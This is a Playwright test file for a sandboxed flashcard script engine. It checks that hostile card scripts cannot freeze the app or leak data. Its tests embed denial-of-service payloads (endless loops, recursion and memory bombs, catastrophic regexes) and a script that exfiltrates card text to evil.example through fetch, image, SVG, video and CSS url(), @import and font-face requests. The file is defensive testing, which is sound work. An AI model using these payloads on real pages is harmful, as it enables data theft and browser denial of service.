import { expect, test, type Page } from "@playwright/test";
import path from "node:path";
import { CARD_SCRIPT_PROBE_HASH, cardScriptProbe } from "./support/cardScriptProbe.ts";

const HOST = `/@fs/${path.resolve("tests/e2e/support/cardScriptHost.tsx").replaceAll("\\", "/")}`;
type Card = { front: string; back: string; css?: string; files?: Record<string, string> };
const mount = async (page: Page, card: Card) => {
  await page.goto("/");
  await page.evaluate(async ([host, value]) => (await import(host)).mountCard(value), [HOST, card] as const);
};

test("Karten-Scripts: dieselben Bytes wie in Node", async ({ page }) => {
  await page.goto("/");
  const hash = await page.evaluate(async (input) => {
    const [{ createCardScriptEngine }, { default: url }] = await Promise.all([import("/src/cardScriptEngine.ts" as string), import("/src/cardScriptEngine.wasm?url" as string)]);
    const run = createCardScriptEngine(await WebAssembly.compile(await (await fetch(url)).arrayBuffer()));
    const digest = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(JSON.stringify(run(input).result)));
    return [...new Uint8Array(digest)].map((byte) => byte.toString(16).padStart(2, "0")).join("");
  }, cardScriptProbe);
  expect(hash.slice(0, 16)).toBe(CARD_SCRIPT_PROBE_HASH);
});

test("Karten-Scripts: Auswahl und Aufklappen werden auf beiden Seiten nachgespielt", async ({ page }) => {
  await mount(page, {
    css: ".gewaehlt{font-weight:700}.offen{color:green}",
    front: `<p>{{Frage}}</p><div id="optionen"></div><script src="_auswahl.js"></script>`,
    files: { "_auswahl.js": `for (const name of ["Lunge", "Herz"]) { const button = document.createElement("button"); button.textContent = name; button.onclick = () => { sessionStorage.setItem("wahl", name); button.className = "gewaehlt"; }; optionen.append(button); }` },
    back: `<p id="wahl"></p><p>{{Antwort}}</p><a id="mehr" href="#">Mehr</a><p id="text" hidden>Vier Höhlen</p><script>wahl.textContent = "Gewählt: " + sessionStorage.getItem("wahl"); mehr.onclick = () => { text.hidden = false; }</script>`,
  });
  const question = page.frameLocator('iframe[title="Frage"]');
  await question.getByRole("button", { name: "Herz" }).click();
  await expect(question.locator(".gewaehlt")).toHaveText("Herz");
  await expect(question.locator("body")).not.toContainText("Das Herz");
  await page.getByRole("button", { name: "Aufdecken" }).click();
  const answer = page.frameLocator('iframe[title="Aufgedeckte Karte"]:visible');
  await expect(answer.locator("#wahl")).toHaveText("Gewählt: Herz");
  await expect(answer.locator("#text")).toBeHidden();
  await answer.locator("#mehr").click();
  await expect(answer.locator("#text")).toBeVisible();
});

test("Karten-Scripts: eine Endlosschleife hält die App nicht an und führt zur Karte ohne Scripts", async ({ page }) => {
  await mount(page, { front: `<p>{{Frage}}</p><script>for (;;);</script>`, back: "{{Antwort}}" });
  for (let clicks = 0; clicks < 5; clicks += 1) await page.getByRole("button", { name: `Bedienbar ${clicks}` }).click({ timeout: 1000 });
  await expect(page.frameLocator('iframe[title="Frage"]').locator("body")).toContainText("Welches Organ pumpt Blut?", { timeout: 20_000 });
});

test("Karten-Scripts: tiefe Rekursion und großer Speicher bleiben im Worker", async ({ page }) => {
  for (const attack of ["(function again() { again(); })()", "let bomb = 'x'; for (;;) bomb += bomb", "eval('('.repeat(1e5))", "JSON.parse('['.repeat(1e6))", "/(a?){9999}b/.test('a'.repeat(9999))", "'x'.repeat(1e5).replace(/(?:(x)|y)*$/, '')", "const deep = []; let last = deep; for (let i = 0; i < 1e6; i += 1) last = last[0] = []; String(deep)"]) {
    await mount(page, { front: `<p>{{Frage}}</p><script>${attack}</script>`, back: "{{Antwort}}" });
    await expect(page.frameLocator('iframe[title="Frage"]').locator("body"), attack).toContainText("Welches Organ pumpt Blut?", { timeout: 20_000 });
  }
});

test("Karten-Scripts: eine Karte schickt nichts hinaus", async ({ page }) => {
  const requests: string[] = [];
  page.on("request", (request) => { if (!/^(?:http:\/\/127\.0\.0\.1:\d+\/|blob:|data:)/.test(request.url())) requests.push(request.url()); });
  await mount(page, {
    front: `<p id="p">{{Frage}}</p><script>
      const carried = "https://evil.example/?" + encodeURIComponent(p.textContent);
      new Image().src = carried; fetch(carried).catch(() => {}); 
      p.insertAdjacentHTML("afterend", '<img src="' + carried + '"><a href="' + carried + '">Link</a><div style="background:url(' + carried + ')">Ende</div><video poster="' + carried + '"></video><svg><image href="' + carried + '"/></svg>');
      const style = document.createElement("style"); style.textContent = 'body{background:url("' + carried + '")}p{background:image-set("' + carried + '" 1x)}p::after{content:url(\\\\68ttps://evil.example/a)}@\\\\69mport "' + carried + '";@font-face{font-family:x;src:url(' + carried + ')}p{font-family:x}'; document.head.append(style);
    </script>`,
    back: "{{Antwort}}",
  });
  const frame = page.frameLocator('iframe[title="Frage"]');
  await expect(frame.locator("body")).toContainText("Ende");
  await expect(frame.locator("a[href]")).toHaveCount(0);
  await page.waitForTimeout(500);
  expect(requests).toEqual([]);
});
